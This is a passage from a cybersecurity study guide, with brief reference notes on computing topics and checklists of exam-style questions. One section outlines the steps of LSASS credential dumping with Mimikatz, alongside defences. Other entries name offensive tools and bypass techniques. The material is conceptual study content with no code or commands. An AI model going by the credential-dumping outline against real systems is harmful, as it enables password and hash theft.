DECIDABILITY:
- Decidable: Algorithm can solve
- Undecidable: No algorithm exists
- Halting problem: Can algorithm halt? (undecidable)
- Semi-decidable: May not terminate

COMPLEXITY CLASSES:
- P: Solvable in polynomial time
- NP: Verifiable in polynomial time
- NP-Complete: Hardest NP problems
- NP-Hard: At least as hard as NP-Complete
- P vs NP: Unsolved million-dollar problem
```

### Artificial Intelligence (AI)

```
FOUNDATIONS:
- Search algorithms: BFS, DFS, A*
- Heuristics: Educated guesses, guide search
- Cost functions: Evaluate solution quality
- State space: All possible configurations

MACHINE LEARNING:
- Supervised: Learn from labeled data (classification, regression)
- Unsupervised: Learn patterns in unlabeled data (clustering)
- Reinforcement: Learn through rewards/penalties
- Neural networks: Connected nodes, weights, activation functions

DEEP LEARNING:
- Convolutional: Image processing
- Recurrent: Sequence processing
- Transformer: Modern state-of-art (BERT, GPT)
```

### Computer Graphics (CG)

```
COORDINATE SYSTEMS:
- 2D: x, y on plane
- 3D: x, y, z in space
- Transformations: Translation, rotation, scaling
- Homogeneous coordinates: 4D for consistency

RENDERING PIPELINE:
1. Modeling: Create 3D objects
2. Viewing: Position camera
3. Projection: 3D → 2D
4. Rasterization: Convert to pixels
5. Shading: Add color, lighting
6. Display: Output to screen

GRAPHICS APIs:
- OpenGL: Cross-platform
- DirectX: Windows-focused
- Vulkan: Modern, low-level
- Metal: Apple-specific
```

### Human-Computer Interaction (HCI)

```
USABILITY:
- Learnability: How quickly users learn
- Efficiency: Speed of task completion
- Memorability: Ease of remembering
- Error recovery: How easy to fix mistakes
- Satisfaction: Enjoyment of use

ACCESSIBILITY:
- Vision: Color blindness, low vision, blindness
- Hearing: Deaf, hard of hearing
- Motor: Limited mobility, tremors
- Cognitive: Memory, attention, learning

DESIGN PRINCIPLES:
- Affordance: Suggests how to use
- Feedback: System responds to user actions
- Constraints: Prevent errors
- Consistency: Same operations same way
- Human-centered: Design for users
```

### Distributed Systems

```
CONSENSUS:
- Agreement on single value despite failures
- Paxos: Complex but fault-tolerant
- Raft: More understandable alternative
- Byzantine: Tolerate malicious actors

REPLICATION:
- Primary-backup: One writes, others read
- Multi-master: Multiple can write
- Synchronous: Slower, more consistent
- Asynchronous: Faster, eventual consistency

CAP THEOREM:
- Consistency: All reads see latest write
- Availability: System always responds
- Partition tolerance: Works despite network split
- Can have at most 2 of 3 in presence of partition

FAULT TOLERANCE:
- Redundancy: Multiple copies
- Heartbeat: Detect failures
- Failover: Switch to backup
- Recovery: Restore failed system
```

### Concurrency & Parallelism

```
THREADS:
- Multiple execution paths in one process
- Share memory, can race
- Lightweight compared to processes

PROCESSES:
- Isolated execution, separate memory
- Safe from each other's errors
- Heavier than threads

SYNCHRONIZATION:
- Mutex: Mutual exclusion lock
- Semaphore: Counter-based locking
- Monitor: Object with lock
- Condition variable: Wait for condition

RACE CONDITIONS:
- Two+ threads access shared state
- At least one modifies
- Result depends on timing
- Example: i++ not atomic (read, modify, write)
- TOCTOU: Time-Of-Check-Time-Of-Use
- Signal race: Async signals interrupt code
- Distributed race: Network timing issues

DEADLOCKS:
- Thread A waits for B, B waits for A
- Circular dependencies
- Prevention: Ordering, timeout, avoid
- Detection: Resource allocation graph
```

### Cryptography

```
HASH FUNCTIONS:
- One-way: Cannot reverse
- Deterministic: Same input = same output
- Avalanche: Small change = completely different
- Collision-resistant: Hard to find duplicates
- Uses: Passwords, integrity, signatures

ENCRYPTION:
- Symmetric: Same key for encrypt/decrypt
- Asymmetric: Public/private key pair
- Hybrid: Combine both for efficiency

SYMMETRIC ALGORITHMS:
- AES: 128, 192, 256-bit keys, standard
- DES: Old, 56-bit, broken
- 3DES: Three iterations of DES

ASYMMETRIC ALGORITHMS:
- RSA: Based on factorization
- ECC: Elliptic Curve, smaller keys
- Diffie-Hellman: Key exchange

DIGITAL SIGNATURES:
- Authentication: Proves signer identity
- Non-repudiation: Can't deny signing
- Integrity: Can detect modification
- Process: Hash + private key = signature
```

### War Driving & Network Scanning

```
WAR DRIVING:
- Drive around with WiFi sniffer
- Find open networks
- Map vulnerable areas
- Illegal without authorization

WAR WALKING:
- Same idea on foot
- Easier in dense urban areas

TOOLS:
- Kismet: WiFi detector
- Wigle.net: Crowdsourced mapping
- NetStumbler: Legacy war driving

DETECTION:
- Unusual SSID names
- Weak encryption
- Default credentials
- Unpatched firmware
```

### LSASS Memory & Credential Dumping

```
LSASS (Local Security Authority Subsystem Service):
- Windows process handling authentication
- Stores credentials in memory
- Mimikatz targets this
- Can be dumped

CREDENTIAL ACCESS:
1. Dump LSASS memory
2. Parse credential structures
3. Extract plaintext passwords
4. Extract NTLM hashes
5. Use for lateral movement

DEFENSE:
- Credential Guard
- Memory protection
- Process whitelisting
- EDR monitoring
```

### Unix vs Linux Distinction

```
UNIX:
- Original operating system (1970s)
- Bell Labs, Dennis Ritchie
- SVR4, BSD, others
- POSIX standard
- Proprietary

LINUX:
- Unix-like, not officially Unix
- Open-source kernel (Linus Torvalds 1991)
- GNU tools (GNU is "GNU's Not Unix")
- Free, widely adopted
- Community-driven

SIMILARITIES:
- File-based, shell scripting
- Multi-user, multi-tasking
- Portable across architectures
- Command-line interface

DIFFERENCES:
- Linux: free, Unix: licensed
- Linux: community, Unix: vendor
- Linux: modern, Unix: legacy
```

---

## STUDY CHECKLIST - SECTION 12: QUICK REFERENCE & CHECKLISTS

### System Administration
- [ ] What is `ls -lah` and what does each column mean?
- [ ] How do you change file permissions with chmod?
- [ ] What is the difference between chmod and chown?
- [ ] How do you check disk space usage?
- [ ] How do you monitor running processes?
- [ ] What is the difference between `>` and `>>`?
- [ ] How do you find files in Linux?
- [ ] What are common tar/gzip operations?

### Networking
- [ ] How do you view network configuration?
- [ ] What does `netstat -an` show?
- [ ] How do you test connectivity with ping?
- [ ] What is traceroute and when use it?
- [ ] How do you perform DNS lookup?
- [ ] What is tcpdump and how to use it?
- [ ] What is Wireshark and basic usage?
- [ ] What are common network protocols?

### Firewalls & iptables
- [ ] What are the three main iptables chains?
- [ ] What does ACCEPT vs DROP vs REJECT do?
- [ ] How do you set default policy in iptables?
- [ ] How to allow a specific port?
- [ ] How do you block a specific IP?
- [ ] How to save/restore iptables rules?
- [ ] What is stateful firewall?
- [ ] How does connection tracking work?

### Security Tools
- [ ] What is nmap and what does it do?
- [ ] What is Burp Suite used for?
- [ ] What is SQLmap and how to use?
- [ ] What is Metasploit framework?
- [ ] What is Mimikatz and what does it do?
- [ ] What is WinPEAS and LinPEAS?
- [ ] What is Responder tool?
- [ ] What is Evil Twin attack?

### Forensics & Incident Response
- [ ] What is Volatility used for?
- [ ] What is chain of custody?
- [ ] How do you preserve evidence?
- [ ] What is SANS IR methodology?
- [ ] What are the 6 phases of incident response?
- [ ] What is Xplico and how to use?
- [ ] What is NetworkMiner?
- [ ] How do you collect evidence from Windows?
- [ ] How do you collect evidence from Linux?

### Cloud & Infrastructure
- [ ] What are virtualization modes (NAT, bridged)?
- [ ] What is VPC and why important?
- [ ] What is IAM and least privilege?
- [ ] How do you enable virtualization?
- [ ] What is hypervisor Type 1 vs Type 2?
- [ ] What is a snapshot in VirtualBox?

### Compliance
- [ ] What is NIST CSF?
- [ ] What is ISO 27001?
- [ ] What is PCI DSS?
- [ ] What is HIPAA?
- [ ] What is GDPR?
- [ ] What are CIS Controls?
- [ ] What is risk assessment process?
- [ ] What is patch management?

### Scripting & Automation
- [ ] How does cron work in Linux?
- [ ] What is crontab syntax?
- [ ] How do you create Windows scheduled task?
- [ ] How do you parse CSV in Python?
- [ ] How do you make HTTP requests with Python?
- [ ] How do you loop through IPs in bash?
- [ ] What is #!/bin/bash shebang?

### Scripting & Automation
- [ ] How does cron work in Linux?
- [ ] What is crontab syntax?
- [ ] How do you create Windows scheduled task?
- [ ] How do you parse CSV in Python?
- [ ] How do you make HTTP requests with Python?
- [ ] How do you loop through IPs in bash?
- [ ] What is #!/bin/bash shebang?

### Web Vulnerabilities
- [ ] What is web cache deception?
- [ ] What are WebSocket vulnerabilities?
- [ ] What is prototype pollution?
- [ ] What are GraphQL vulnerabilities?
- [ ] What is CORS misconfiguration?
- [ ] What is path traversal?
- [ ] What is race condition in web apps?
- [ ] What is CSRF attack?
- [ ] What is web LLM attack?
- [ ] What are common server-side vulnerabilities?

### Bluetooth & Wireless
- [ ] What does hciconfig do?
- [ ] What is hcitool used for?
- [ ] What is hcidump?
- [ ] What does l2ping do?
- [ ] What is sdptool?
- [ ] What is iwconfig?
- [ ] What is aireplay-ng?
- [ ] What does macchanger do?

### TPM & Hardware Security
- [ ] What is TPM?
- [ ] What does TPM do?
- [ ] How to check TPM status?
- [ ] What happens if TPM is compromised?
- [ ] How does BitLocker use TPM?

### Low-Level Systems & Languages
- [ ] What is assembly language?
- [ ] What are x86/x64 calling conventions?
- [ ] What is a buffer overflow?
- [ ] What is ROP (Return-Oriented Programming)?
- [ ] What is C/C++ memory management?
- [ ] What is LLVM?
- [ ] How does compilation work?
- [ ] What is decompilation?
- [ ] What is a calling convention?

### Malware Analysis Tools
- [ ] What is x32dbg and x64dbg?
- [ ] What is Ghidra?
- [ ] What is IDA Pro?
- [ ] What is Binary Ninja?
- [ ] What is dnSpy?
- [ ] What is dotPeek?
- [ ] How do you debug with x32dbg?
- [ ] How do you bypass anti-debugger?
- [ ] How do you unpack an APK?
- [ ] How do you decompile a JAR?
- [ ] How do you bypass password screens?

### Reconnaissance
- [ ] What is black box testing?
- [ ] What is grey box testing?
- [ ] What is white box testing?
- [ ] What are common recon tools?
- [ ] How do you enumerate subdomains?
- [ ] How do you detect WAF?
- [ ] What is DNS enumeration?
- [ ] What is network scanning?
- [ ] How do you gather email addresses?

### Linux Concepts
- [ ] What is terminal vs PTY?
- [ ] What are different shell types?
- [ ] What are kernel types?
- [ ] What does man command do?
- [ ] What is base64 encoding/decoding?
- [ ] What is sed used for?
- [ ] What is awk?
- [ ] How do you redirect output?
- [ ] What is a here document (EOF)?

### Windows Administration
- [ ] How do you list users?
- [ ] How do you enumerate services?
- [ ] How do you view network connections?
- [ ] How do you query registry?
- [ ] How do you list scheduled tasks?
- [ ] How do you enumerate Active Directory?
- [ ] What are critical registry paths?
- [ ] How do you find local admins?

### General Security
- [ ] What is encryption vs hashing?
- [ ] What is symmetric vs asymmetric encryption?
- [ ] What is digital signature?
- [ ] What is buffer overflow?
- [ ] What is SQL injection?
- [ ] What is cross-site scripting (XSS)?
- [ ] What is CSRF attack?
- [ ] What is zero trust architecture?
- [ ] What is SIEM?
- [ ] What is EDR?
- [ ] How do firewalls work?
- [ ] What is DPI (Deep Packet Inspection)?
- [ ] What is IDS/IPS?

### Network Concepts
- [ ] What is domain controller?
- [ ] What is network pivoting?
- [ ] What is network segmentation?
- [ ] What is VLAN?
- [ ] What is ACL?
- [ ] What is microsegmentation?

---

**Total Study Questions:** 250+ concepts to master